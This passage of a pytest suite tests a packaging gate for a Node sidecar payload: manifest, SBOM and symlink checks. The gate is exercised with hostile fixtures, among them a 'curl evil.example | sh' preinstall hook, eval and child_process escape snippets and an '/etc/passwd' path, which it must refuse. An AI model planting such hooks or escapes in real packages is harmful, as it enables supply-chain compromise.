        manifest["node"]["official_sha256"]["win-x64/node.exe"] = \
            hashlib.sha256(b"swapped").hexdigest()
        path.write_text(json.dumps(manifest), encoding="utf-8")
    elif mutate == "extra_runtime":
        (app / "runtime-node" / "extra.dll").write_bytes(b"x")
    elif mutate == "test_leak":
        (app / "sidecar" / "src" / "server.test.ts").write_text(
            "export {};", encoding="utf-8")
    elif mutate == "fake_license":
        (app / "runtime-node" / "LICENSE").write_text(
            "MIT License\n", encoding="utf-8")
    elif mutate == "stray_sidecar":
        (app / "sidecar" / "src" / "secret.key").write_text(
            "x", encoding="utf-8")
    elif mutate == "missing_core":
        (app / "sidecar" / "src" / "budget-policy.ts").unlink()
    elif mutate == "tamper_core":
        (app / "sidecar" / "src" / "budget-policy.ts").write_text(
            "export const budget = 2;", encoding="utf-8")
    elif mutate == "sbom_drift":
        # Source and payload drift together (byte identity holds);
        # only the manifest cross-check can catch it.
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            for entry in registration["components"]:
                if entry.get("name") == "node":
                    entry["version"] = "24.22.1"
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "malformed_manifest":
        for root in (app, source):
            path = root / "packaging" / "dual-engine-manifest.json"
            manifest = json.loads(path.read_text(encoding="utf-8"))
            manifest["node"] = "24.24.0"
            path.write_text(json.dumps(manifest), encoding="utf-8")
    elif mutate == "truncated_license":
        (app / "runtime-node" / "LICENSE").write_text(
            _OFFICIAL_LICENSE_HEAD + "truncated tail\n",
            encoding="utf-8")
    elif mutate == "sbom_duplicate":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            node_entry = next(
                c for c in registration["components"]
                if c.get("name") == "node")
            drifted = dict(node_entry, version="24.22.1")
            registration["components"].insert(0, drifted)
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "manifest_floor_drift":
        for root in (app, source):
            path = root / "packaging" / "dual-engine-manifest.json"
            manifest = json.loads(path.read_text(encoding="utf-8"))
            manifest["node"]["version"] = "24.22.1"
            path.write_text(json.dumps(manifest), encoding="utf-8")
            sbom_path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(
                sbom_path.read_text(encoding="utf-8"))
            for entry in registration["components"]:
                if entry.get("name") == "node":
                    entry["version"] = "24.22.1"
            sbom_path.write_text(
                json.dumps(registration), encoding="utf-8")
    elif mutate == "malformed_package":
        path = app / "sidecar" / "package.json"
        package = json.loads(path.read_text(encoding="utf-8"))
        package["scripts"] = "node src/server.ts"
        path.write_text(json.dumps(package), encoding="utf-8")
    elif mutate == "node_modules_leak":
        evil = app / "sidecar" / "node_modules" / "evil"
        evil.mkdir(parents=True)
        (evil / "index.ts").write_text(
            "export const x = 1;", encoding="utf-8")
    elif mutate == "package_preinstall":
        # Source and payload drift together (byte identity holds);
        # only the exact package shape can catch it.
        for root in (app, source):
            path = root / "sidecar" / "package.json"
            package = json.loads(path.read_text(encoding="utf-8"))
            package["scripts"]["preinstall"] = "curl evil.example | sh"
            path.write_text(json.dumps(package), encoding="utf-8")
    elif mutate == "sbom_junk_component":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            registration["components"] += ["evil", {"version": "9"}]
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "sbom_node_source_drift":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            for entry in registration["components"]:
                if entry.get("name") == "node":
                    entry["source"] = "https://evil.example/"
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "sbom_top_drift":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            registration["evil_key"] = 1
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "manifest_symlink":
        path = app / "packaging" / "dual-engine-manifest.json"
        elsewhere = app / "elsewhere.json"
        elsewhere.write_bytes(path.read_bytes())
        path.unlink()
        path.symlink_to(elsewhere)
    elif mutate == "runtime_empty_dir":
        (app / "runtime-node" / "extra-dir").mkdir()
    elif mutate == "sidecar_empty_dir":
        (app / "sidecar" / "empty-dir").mkdir()
    elif mutate in ("sidecar_dir_symlink", "packaging_dir_symlink"):
        rel = "sidecar" if mutate.startswith("sidecar") else "packaging"
        os.rename(app / rel, app / (rel + "-real"))
        (app / rel).symlink_to(app / (rel + "-real"),
                               target_is_directory=True)
    elif mutate == "fifo_sidecar":
        os.mkfifo(app / "sidecar" / "src" / "evil.ts")
    elif mutate == "fifo_runtime":
        os.mkfifo(app / "runtime-node" / "evil.dll")
    elif mutate == "sbom_text_types":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            registration["date"] = 123
            registration["note"] = {"x": 1}
            registration["vulnerability_handling"] = "none"
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "package_description_int":
        for root in (app, source):
            path = root / "sidecar" / "package.json"
            package = json.loads(path.read_text(encoding="utf-8"))
            package["description"] = 123
            path.write_text(json.dumps(package), encoding="utf-8")
    elif mutate == "duplicate_package_key":
        # First scripts object carries preinstall; last-wins
        # parsers hide it, strict parsing must refuse the file.
        for root in (app, source):
            path = root / "sidecar" / "package.json"
            text = path.read_text(encoding="utf-8").lstrip()
            path.write_text(
                '{"scripts": {"preinstall": "curl evil.example | sh",'
                ' "start": "node src/server.ts"},' + text[1:],
                encoding="utf-8")
    elif mutate == "duplicate_manifest_key":
        for root in (app, source):
            path = root / "packaging" / "dual-engine-manifest.json"
            text = path.read_text(encoding="utf-8").lstrip()
            path.write_text('{"schema_version": 999,' + text[1:],
                            encoding="utf-8")
    elif mutate == "nvmrc_drift":
        for root in (app, source):
            (root / "sidecar" / ".nvmrc").write_text(
                "20.0.0\n", encoding="utf-8")
    elif mutate in ("case_collision", "reserved_name", "ads_colon",
                    "node_modules_upper", "invalid_utf8_ts",
                    "tsconfig_drift", "notice_missing"):
        rel, content = {
            "case_collision": ("src/Budget-Policy.ts", b"export {};"),
            "reserved_name": ("src/CON.ts", b"export {};"),
            "ads_colon": ("src/evil:ads.ts", b"export {};"),
            "node_modules_upper": (
                "NODE_MODULES/evil/index.ts", b"export {};"),
            "invalid_utf8_ts": ("src/evil.ts", b"\xff\xfe export {}"),
            "tsconfig_drift": (
                "tsconfig.json",
                b'{"compilerOptions": {"module": "commonjs",'
                b' "allowJs": true}}'),
            "notice_missing": (None, None),
        }[mutate]
        for root in (app, source):
            if rel is None:
                (root / "sidecar" / "NOTICE.md").unlink()
            else:
                target = root / "sidecar" / rel
                target.parent.mkdir(parents=True, exist_ok=True)
                target.write_bytes(content)
    elif mutate == "empty_server":
        for root in (app, source):
            (root / "sidecar" / "src" / "server.ts").write_text(
                "", encoding="utf-8")
    elif mutate in ("sbom_junk_component2", "sbom_date_banana",
                    "sbom_sidecar_license", "sbom_upstream_license"):
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            if mutate == "sbom_junk_component2":
                registration["components"].append(
                    {"name": "evil-lib", "version": "9.9.9",
                     "license": "MIT"})
            elif mutate == "sbom_date_banana":
                registration["date"] = "banana"
            elif mutate == "sbom_upstream_license":
                for entry in registration["components"]:
                    if entry.get("name") == "rakazo":
                        entry["license"] = "MIT"
            else:
                for entry in registration["components"]:
                    if entry.get("name") == "jarvis-node-sidecar":
                        entry["license"] = "MIT"
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate in ("package_surrogate", "package_description_space"):
        for root in (app, source):
            path = root / "sidecar" / "package.json"
            package = json.loads(path.read_text(encoding="utf-8"))
            package["description"] = "x"
            text = json.dumps(package)
            if mutate == "package_surrogate":
                text = text.replace('"x"', '"\\ud800"')
            else:
                text = text.replace('"x"', '" "')
            path.write_text(text, encoding="utf-8")
    elif mutate in ("import_bare", "import_escape",
                    "import_missing_test", "dynamic_import",
                    "escape_builtin"):
        snippet = {
            "import_bare": 'import x from "evil-pkg";',
            "import_escape": 'import x from "../../outside.ts";',
            "import_missing_test":
                'import x from "./budget-policy.test.ts";',
            "dynamic_import": "const m = await import(name);",
            "escape_builtin":
                'import { spawn } from "node:child_process";',
        }[mutate]
        for root in (app, source):
            path = root / "sidecar" / "src" / "server.ts"
            path.write_text(
                path.read_text(encoding="utf-8") + "\n" + snippet,
                encoding="utf-8")
    elif mutate in ("extra_json", "root_ts"):
        rel = "evil.json" if mutate == "extra_json" else "root.ts"
        for root in (app, source):
            (root / "sidecar" / rel).write_text(
                "{not json" if rel.endswith(".json") else "export {};",
                encoding="utf-8")
    elif mutate == "case_variant_top":
        (app / "Sidecar").mkdir()
        (app / "Sidecar" / "evil.ts").write_text(
            "export {};", encoding="utf-8")
    elif mutate == "sbom_field_types":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            entry = registration["components"][1]
            entry["evil_key"] = 1
            entry["paths"] = 123
            entry["notice_file"] = None
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "manifest_hardlink":
        path = app / "packaging" / "dual-engine-manifest.json"
        elsewhere = app / "elsewhere.json"
        elsewhere.write_bytes(path.read_bytes())
        path.unlink()
        os.link(elsewhere, path)
    elif mutate == "nfc_collision":
        for root in (app, source):
            (root / "sidecar" / "src" / "café.ts").write_text(
                "export {};", encoding="utf-8")
            (root / "sidecar" / "src" / "cafe\u0301.ts").write_text(
                "export {};", encoding="utf-8")
    elif mutate in ("import_comment_bare", "import_escaped_builtin",
                    "import_query", "dynamic_code"):
        snippet = {
            "import_comment_bare": 'import x from /*c*/ "evil-pkg";',
            "import_escaped_builtin":
                r'import { spawn } from "node:child_\u0070rocess";',
            "import_query": 'import x from "./budget-policy.ts?x=1";',
            "dynamic_code": 'const f = new Function("return 1");',
        }[mutate]
        for root in (app, source):
            path = root / "sidecar" / "src" / "server.ts"
            path.write_text(
                path.read_text(encoding="utf-8") + "\n" + snippet,
                encoding="utf-8")
    elif mutate == "orphan_core":
        for root in (app, source):
            (root / "sidecar" / "src" / "orphan.ts").write_text(
                "export const orphan = 1;", encoding="utf-8")
    elif mutate == "notice_truncated":
        for root in (app, source):
            (root / "sidecar" / "NOTICE.md").write_text(
                "# Dual-engine sidecar third-party notices\n",
                encoding="utf-8")
    elif mutate in ("sbom_dup_component_name",
                    "sbom_node_payload_path", "sbom_upstream_source",
                    "sbom_paths_absolute",
                    "sbom_license_file_outside", "sbom_zero_version"):
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            if mutate == "sbom_dup_component_name":
                registration["components"][2][
                    "sbom_component_name"] = registration[
                        "components"][1]["sbom_component_name"]
            elif mutate == "sbom_node_payload_path":
                for entry in registration["components"]:
                    if entry.get("name") == "node":
                        entry["payload_path"] = "runtime-node/evil.exe"
            elif mutate == "sbom_upstream_source":
                registration["components"][1]["source"] = \
                    "https://evil.example/"
            elif mutate == "sbom_paths_absolute":
                registration["components"][1]["paths"] = \
                    ["/etc/passwd"]
            elif mutate == "sbom_license_file_outside":
                registration["components"][1]["license_file"] = \
                    "docs/nonexistent/LICENSE.txt"
            else:
                registration["components"][1]["version"] = "0" * 40
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "huge_ts":
        for root in (app, source):
            (root / "sidecar" / "src" / "budget-policy.ts").write_text(
                "//" + "x" * 1_100_000 + "\nexport const budget = 1;",
                encoding="utf-8")
    elif mutate == "case_variant_trailing":
        (app / "sidecar ").mkdir()
        (app / "sidecar " / "evil.ts").write_text(
            "export {};", encoding="utf-8")
    elif mutate == "reserved_stem_space":
        for root in (app, source):
            (root / "sidecar" / "src" / "CON .ts").write_text(
                "export {};", encoding="utf-8")
    elif mutate == "deep_sbom":
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            registration["note"] = "x"
            path.write_text(
                json.dumps(registration).replace(
                    '"x"', "[" * 5000 + "]" * 5000),
                encoding="utf-8")
    elif mutate in ("import_line_comment_bare", "import_bang_bare",
                    "dynamic_code_comment", "escape_module",
                    "escape_https", "globalthis_eval"):
        snippet = {
            "import_line_comment_bare":
                'import x from //c\n"evil-pkg";',
            "import_bang_bare": r'import x from "evil\u{70}kg";',
            "dynamic_code_comment": 'eval /*c*/ ("1");',
            "escape_module":
                'import { createRequire as cr } from "node:module";',
            "escape_https": 'import "node:https";',
            "globalthis_eval": 'globalThis["eval"]("1");',
        }[mutate]
        for root in (app, source):
            path = root / "sidecar" / "src" / "server.ts"
            path.write_text(
                path.read_text(encoding="utf-8") + "\n" + snippet,
                encoding="utf-8")
    elif mutate in ("sbom_enterprise_path", "sbom_family_mismatch",
                    "sbom_type_identity", "sbom_future_date",
                    "sbom_paths_duplicate"):
        for root in (app, source):
            path = root / "compliance" / "DUAL-ENGINE-SBOM.json"
            registration = json.loads(path.read_text(encoding="utf-8"))
            if mutate == "sbom_enterprise_path":
                registration["components"][1]["paths"] = \
                    ["enterprise/evil.ts"]
            elif mutate == "sbom_family_mismatch":
                registration["components"][1][
                    "sbom_component_name"] = \
                    "openclaw/dual-engine-computer-recovery"
            elif mutate == "sbom_type_identity":
                registration["components"][1]["type"] = "runtime"
                registration["components"][1]["version"] = "1.2.3"
            elif mutate == "sbom_future_date":
                registration["date"] = "2999-01-01"
            else:
                paths = registration["components"][1]["paths"]
                registration["components"][1]["paths"] = \
                    paths + paths[:1]
            path.write_text(json.dumps(registration), encoding="utf-8")
    elif mutate == "extra_packaging_file":
        (app / "packaging" / "evil.py").write_text(
            "x", encoding="utf-8")
    elif mutate == "extra_compliance_file":
        (app / "compliance" / "evil.json").write_text(
            "{}", encoding="utf-8")
    elif mutate == "prev_manifest_garbage":
        (app / "packaging" /
         "dual-engine-manifest.prev.json").write_text(
            "{}", encoding="utf-8")
    problems = gate.check_dual_engine_payload(app, source_root=source)
    assert any(needle in problem for problem in problems), problems


def test_verify_payload_clean_runs_dual_gate(tmp_path):
    verify = _load("pack_verify_payload_clean9",
                   "packaging/verify_payload_clean.py")
    app, _source = _payload_tree(tmp_path)
    # Payload manifest/SBOM differ from repo source in this fixture
    # (fake exe hash registered), so the dual gate must report --
    # existence alone previously passed this tree's dual surface.
    problems = verify.check(app)
    assert any(category == "双引擎随包不完整"
               for category, _rel in problems), problems
    # Secret scan must not read the official node.exe binary.
    assert "runtime-node/" in verify.SECRET_SCAN_SKIP_PREFIXES


def test_smoke_dual_gate_fails_closed(tmp_path):
    smoke = _load("pack_smoke_payload9", "packaging/smoke_payload.py")
    status, detail = smoke._dual_engine_check(tmp_path)
    assert status == "FAIL" and "缺少双引擎随包文件" in detail
    app, _source = _payload_tree(tmp_path)
    status, detail = smoke._dual_engine_check(app)
    # Fixture manifest is not byte-identical to the repo source.
    assert status == "FAIL" and "字节不一致" in detail


@pytest.mark.parametrize("rel", ["sidecar", "runtime-node",
                                 "packaging", "compliance"])
def test_stage_payload_refuses_symlinked_app_dirs(tmp_path, rel):
    """Thirteenth C: a reused payload tree whose dual-engine
    directories are symlinks must refuse cleanly -- packaging/
    compliance symlinks previously wrote the manifest/SBOM
    through to outside the app tree and reported success, and
    sidecar/runtime-node symlinks crashed rmtree with a bare
    OSError instead of the registered refusal."""
    stage = _load("pack_stage_payload_nodebundle13",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    outside = tmp_path / "outside"
    app.mkdir()
    outside.mkdir()
    (app / rel).symlink_to(outside, target_is_directory=True)
    with pytest.raises(SystemExit, match="符号链接"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")
    assert list(outside.iterdir()) == []


@pytest.mark.parametrize("rel", [
    "packaging/dual-engine-manifest.json",
    "compliance/DUAL-ENGINE-SBOM.json",
])
def test_stage_payload_refuses_symlinked_target_files(tmp_path, rel):
    """Fourteenth C: a symlinked manifest/SBOM target file in a
    reused payload tree wrote through to outside the app tree
    and reported success (the thirteenth batch only refused
    symlinked ancestor directories)."""
    stage = _load("pack_stage_payload_nodebundle14",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    outside = tmp_path / "outside.txt"
    outside.write_text("ORIGINAL", encoding="utf-8")
    target = app / rel
    target.parent.mkdir(parents=True)
    target.symlink_to(outside)
    with pytest.raises(SystemExit, match="符号链接"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")
    assert outside.read_text(encoding="utf-8") == "ORIGINAL"


@pytest.mark.parametrize("rel", [
    "sidecar", "runtime-node", "packaging", "compliance",
    "packaging/dual-engine-manifest.json",
])
def test_stage_payload_refuses_reused_tree_shape_drift(tmp_path, rel):
    """Fourteenth C: reused-tree shape drift (a plain file where
    a payload directory belongs, a directory on the manifest
    target) crashed rmtree/mkdir/copy2 with a bare OSError."""
    stage = _load("pack_stage_payload_nodebundle14b",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    target = app / rel
    if rel.endswith(".json"):
        target.mkdir(parents=True)
    else:
        app.mkdir(parents=True)
        target.write_text("x", encoding="utf-8")
    with pytest.raises(SystemExit, match="拒绝出包"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


@pytest.mark.parametrize("stray_rel", [
    "src/empty-dir", "NODE_MODULES/evil/index.ts", "src/CON.ts",
    "src/evil.ts",
])
def test_stage_payload_refuses_source_shape_drift(
        tmp_path, monkeypatch, stray_rel):
    """Fourteenth C: source empty directories, NODE_MODULES case
    variants, Windows reserved names and FIFOs staged into the
    probe tree (or crashed copytree bare)."""
    stage = _load("pack_stage_payload_nodebundle14c",
                  "packaging/stage_payload.py")
    sidecar = _minimal_sidecar(tmp_path)
    target = sidecar / stray_rel
    if stray_rel.endswith("empty-dir"):
        target.mkdir(parents=True)
    elif stray_rel.endswith("evil.ts"):
        if not hasattr(os, "mkfifo"):
            pytest.skip("no mkfifo on this platform")
        os.mkfifo(target)
    else:
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("export {};", encoding="utf-8")
    monkeypatch.setattr(stage, "SIDECAR_DIR", sidecar)
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="拒绝出包"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


def test_manifest_validator_fourteenth_c_gates():
    """Fourteenth C: formal_package_built drifting to true,
    staged_by drift, extreme health timeouts and whitespace-only
    text registrations passed the sole manifest validator."""
    import copy

    base = _manifest()
    assert validate_manifest(base) == []
    mutations = [
        lambda d: d["bundling"].update(formal_package_built=True),
        lambda d: d["bundling"].update(staged_by="evil.py"),
        lambda d: d["upgrade"]["health_gate"].update(
            timeout_seconds=10 ** 9),
        lambda d: d["upgrade"]["health_gate"].update(
            timeout_seconds=0.0001),
        lambda d: d["node"].update(local_gap=" \t"),
        lambda d: d["python"].update(note=" "),
    ]
    for mutate in mutations:
        manifest = copy.deepcopy(base)
        mutate(manifest)
        assert validate_manifest(manifest), mutate


def test_stage_payload_refuses_symlinked_app_root(tmp_path):
    """Sixteenth C: a symlinked payload root wrote the whole
    payload through to outside the intended tree and reported
    success (the thirteenth batch only refused symlinked
    dual-engine subdirectories)."""
    stage = _load("pack_stage_payload_nodebundle16",
                  "packaging/stage_payload.py")
    outside = tmp_path / "outside"
    outside.mkdir()
    app = tmp_path / "app-link"
    app.symlink_to(outside, target_is_directory=True)
    with pytest.raises(SystemExit, match="符号链接"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")
    assert list(outside.iterdir()) == []


@pytest.mark.parametrize("kind", [
    "broken_symlink_exe", "dir_exe", "fifo_license",
    "broken_symlink_license", "staging_is_file",
])
def test_probe_tree_partial_staging_shapes_abort(tmp_path, kind):
    """Sixteenth C: presence was is_file, so a broken-symlink /
    directory / FIFO staged node.exe or LICENSE (or a staging
    path that is a plain file) read as "not staged" and the
    probe tree skipped silently instead of aborting partial."""
    stage = _load("pack_stage_payload_nodebundle16b",
                  "packaging/stage_payload.py")
    staging = tmp_path / "node-runtime"
    if kind == "staging_is_file":
        staging.write_text("x", encoding="utf-8")
    else:
        staging.mkdir()
        if kind == "broken_symlink_exe":
            (staging / "node.exe").symlink_to(staging / "nope")
        elif kind == "dir_exe":
            (staging / "node.exe").mkdir()
        elif kind == "fifo_license":
            if not hasattr(os, "mkfifo"):
                pytest.skip("no mkfifo on this platform")
            os.mkfifo(staging / "LICENSE")
        else:
            (staging / "LICENSE").symlink_to(staging / "nope")
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="暂存不完整"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=staging)


def test_probe_tree_refuses_garbage_sbom_registration(
        tmp_path, monkeypatch):
    """Sixteenth C: the probe tree never reaches the
    post-assembly gate, so stage only checked SBOM status --
    a garbage registration staged successfully. The shared
    validate_sbom_registration now gates every staging path."""
    stage = _load("pack_stage_payload_nodebundle16c",
                  "packaging/stage_payload.py")
    garbage = tmp_path / "DUAL-ENGINE-SBOM.json"
    garbage.write_text(
        json.dumps({"status": "bundled", "components": "evil"}),
        encoding="utf-8")
    monkeypatch.setattr(
        stage, "DUAL_ENGINE_SBOM_REGISTRATION", garbage)
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="登记校验未通过"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


def test_stage_payload_refuses_symlinked_source_registration(
        tmp_path, monkeypatch):
    """Sixteenth C: a symlinked source manifest staged through
    a mutable target outside the repo; byte identity against
    that same target proved nothing."""
    stage = _load("pack_stage_payload_nodebundle16d",
                  "packaging/stage_payload.py")
    link = tmp_path / "manifest-link.json"
    link.symlink_to(REPO_ROOT / "packaging/dual-engine-manifest.json")
    monkeypatch.setattr(stage, "DUAL_ENGINE_MANIFEST", link)
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="符号链接/硬链接"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


def test_manifest_validator_sixteenth_c_gates():
    """Sixteenth C: non-iterable registered list fields crashed
    the validator bare, duplicate official hashes and a float
    health timeout passed the sole manifest validator."""
    import copy

    base = _manifest()
    assert validate_manifest(base) == []
    mutations = [
        lambda d: d["node"].update(pin_surfaces=123),
        lambda d: d["bundling"].update(payload_paths=123),
        lambda d: d["upgrade"].update(order=123),
        lambda d: d["upgrade"]["health_gate"].update(checks=123),
        lambda d: d["upgrade"]["health_gate"].update(
            timeout_seconds=60.5),
        lambda d: d["node"]["official_sha256"].update(
            {"win-arm64/node.exe":
             d["node"]["official_sha256"]["win-x64/node.exe"]}),
        lambda d: d["node"].update(
            license_sha256=d["node"]["official_sha256"][
                "win-x64/node.exe"]),
    ]
    for mutate in mutations:
        manifest = copy.deepcopy(base)
        mutate(manifest)
        assert validate_manifest(manifest), mutate


def test_manifest_validator_seventeenth_c_gates():
    """Seventeenth C: re-pinning Node/sidecar to a version no
    surface ships (range gates only) and tuple-form registered
    list fields passed the sole manifest validator."""
    import copy

    base = _manifest()
    assert validate_manifest(base) == []
    mutations = [
        lambda d: d["node"].update(version="24.24.1"),
        lambda d: d["sidecar"].update(version="9.9.9"),
        lambda d: d["node"].update(
            pin_surfaces=tuple(d["node"]["pin_surfaces"])),
        lambda d: d["bundling"].update(
            payload_paths=tuple(d["bundling"]["payload_paths"])),
    ]
    for mutate in mutations:
        manifest = copy.deepcopy(base)
        mutate(manifest)
        assert validate_manifest(manifest), mutate


def test_sbom_registration_root_cross_check_seventeenth_c():
    """Seventeenth C: deleting an upstream component from the
    DUAL registration staged successfully; the shared SBOM
    validator now cross-checks the append set against the
    root SBOM dual-engine entries where it is in place."""
    import copy

    gate = _load("pack_dual_engine_payload17",
                 "packaging/dual_engine_payload.py")
    manifest = _manifest()
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    assert gate.validate_sbom_registration(
        registration, manifest, REPO_ROOT) == []
    deleted = copy.deepcopy(registration)
    deleted["components"] = [
        entry for entry in deleted["components"]
        if entry["name"] != "hermes-data-retention"]
    problems = gate.validate_sbom_registration(
        deleted, manifest, REPO_ROOT)
    assert any("总 SBOM" in problem for problem in problems), problems
    drifted = copy.deepcopy(registration)
    for entry in drifted["components"]:
        if entry["name"] == "rakazo":
            entry["version"] = "0" * 39 + "1"
    problems = gate.validate_sbom_registration(
        drifted, manifest, REPO_ROOT)
    assert any("总 SBOM" in problem for problem in problems), problems


def test_stage_payload_refuses_unregistered_registration_files(
        tmp_path):
    """Seventeenth C: unknown packaging/compliance files in a
    reused tree rode the payload; stage refuses before
    copying (same single implementation as the assembled
    gate), and the assembled gate refuses a symlinked root."""
    stage = _load("pack_stage_payload_nodebundle17",
                  "packaging/stage_payload.py")
    for rel in ("packaging/evil.py", "compliance/evil.json"):
        app = tmp_path / rel.split("/")[0]
        (app / rel).parent.mkdir(parents=True)
        (app / rel).write_text("x", encoding="utf-8")
        with pytest.raises(SystemExit, match="未登记件"):
            stage.copy_sidecar(
                app, require_node_runtime=False,
                node_runtime_dir=tmp_path / "empty")
    gate = _load("pack_dual_engine_payload17b",
                 "packaging/dual_engine_payload.py")
    app, source = _payload_tree(tmp_path / "tree")
    link = tmp_path / "app-link"
    link.symlink_to(app, target_is_directory=True)
    problems = gate.check_dual_engine_payload(
        link, source_root=source)
    assert any("随包根是符号链接" in problem
               for problem in problems), problems


def test_eighteenth_c_dynamic_code_and_registration_gates(tmp_path):
    """Eighteenth C: eval/Function as values, optional-call and
    tagged-template forms, unicode-escaped identifiers,
    globalThis/process bracket+concat access, any
    .constructor (AsyncFunction), WebAssembly, Reflect on
    globalThis/process and the wasi/sqlite/v8/sea/test/
    diagnostics/async-hooks/trace/domain builtins all staged
    past the import graph; authority int-bools passed the
    manifest validator; a coordinated SBOM identity drift
    passed both registrations agreeing with each other."""
    import copy

    gate = _load("pack_dual_engine_payload18",
                 "packaging/dual_engine_payload.py")
    sidecar = tmp_path / "sidecar"
    (sidecar / "src").mkdir(parents=True)
    (sidecar / "src" / "server.ts").write_text(
        'import "./core.ts";\n', encoding="utf-8")
    escapes = [
        "const e = eval; e('1');",
        "(0, eval)('1');",
        "eval?.('1');",
        "eval`1`;",
        r"ev\u0061l('1');",
        "const F = Function; F('return 1')();",
        'globalThis["ev" + "al"]("1");',
        'process["dlopen"]({}, "x");',
        'process["binding"]("fs");',
        '({})["constr" + "uctor"];',
        "(async () => {}).constructor('return 1')();",
        "require?.('fs');",
        "require`fs`;",
        "WebAssembly.compile(new Uint8Array());",
        'Reflect.get(globalThis, "eval")("1");',
        'import "node:wasi";',
        'import "node:sqlite";',
        'import "node:v8";',
        'import "node:sea";',
        'import "node:test";',
        'import "node:diagnostics_channel";',
        'import "node:async_hooks";',
        'import "node:trace_events";',
        'import "node:domain";',
    ]
    for snippet in escapes:
        (sidecar / "src" / "core.ts").write_text(
            snippet + "\nexport {};\n", encoding="utf-8")
        problems = gate.sidecar_import_problems(sidecar)
        assert problems, snippet
    # Registered data forms stay allowed: the safety-floor
    # program-name string and the skill-draft detection regex.
    (sidecar / "src" / "core.ts").write_text(
        'export const p = "eval";\n'
        r"export const re = /\b(eval|exec)\s*\(/i;" + "\n",
        encoding="utf-8")
    assert gate.sidecar_import_problems(sidecar) == []

    base = _manifest()
    assert validate_manifest(base) == []
    for mutate in (
            lambda d: d["authority"].update(
                second_truth_forbidden=1),
            lambda d: d["authority"].update(
                sidecar_may_write_db=0)):
        manifest = copy.deepcopy(base)
        mutate(manifest)
        assert validate_manifest(manifest), mutate

    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    assert gate.validate_sbom_registration(
        registration, base, REPO_ROOT) == []
    drifted = copy.deepcopy(registration)
    for entry in drifted["components"]:
        if entry["name"] == "rakazo":
            entry["version"] = "0" * 39 + "1"
    problems = gate.validate_sbom_registration(
        drifted, base, REPO_ROOT)
    assert any("身份集" in problem for problem in problems), problems


# -- Go engine Windows staging (nineteenth C) -----------------------------
# go-engine merged as the file.sha256 sole authority with fail-closed
# no-fallback, but no staging surface carried its Windows binary:
# stage_payload never copied it, the assembled gate never required
# it, CI never built it, and no required list named it -- an install
# would fail closed on every file hash. The chain below pins it.

def _fake_pe(path: Path, machine: int = 0x8664) -> Path:
    """Minimal win-amd64 PE32+ form (MZ + PE signature + machine).

    The staging gate checks PE form, not execution (execution is
    the Windows CI hello smoke); a real Go binary is ~2MB, so the
    fixture pads past the gate's size floor.
    """
    import struct

    header = bytearray(512)
    header[0:2] = b"MZ"
    struct.pack_into("<I", header, 0x3C, 0x80)
    header[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<H", header, 0x84, machine)
    struct.pack_into("<H", header, 0x98, 0x20B)  # PE32+ optional magic
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(bytes(header) + b"\0" * (600 * 1024))
    return path


def _standin_node_staging(tmp_path, stage, monkeypatch):
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text(
        _OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    payload = b"stand-in bytes whose hash we register for this test"
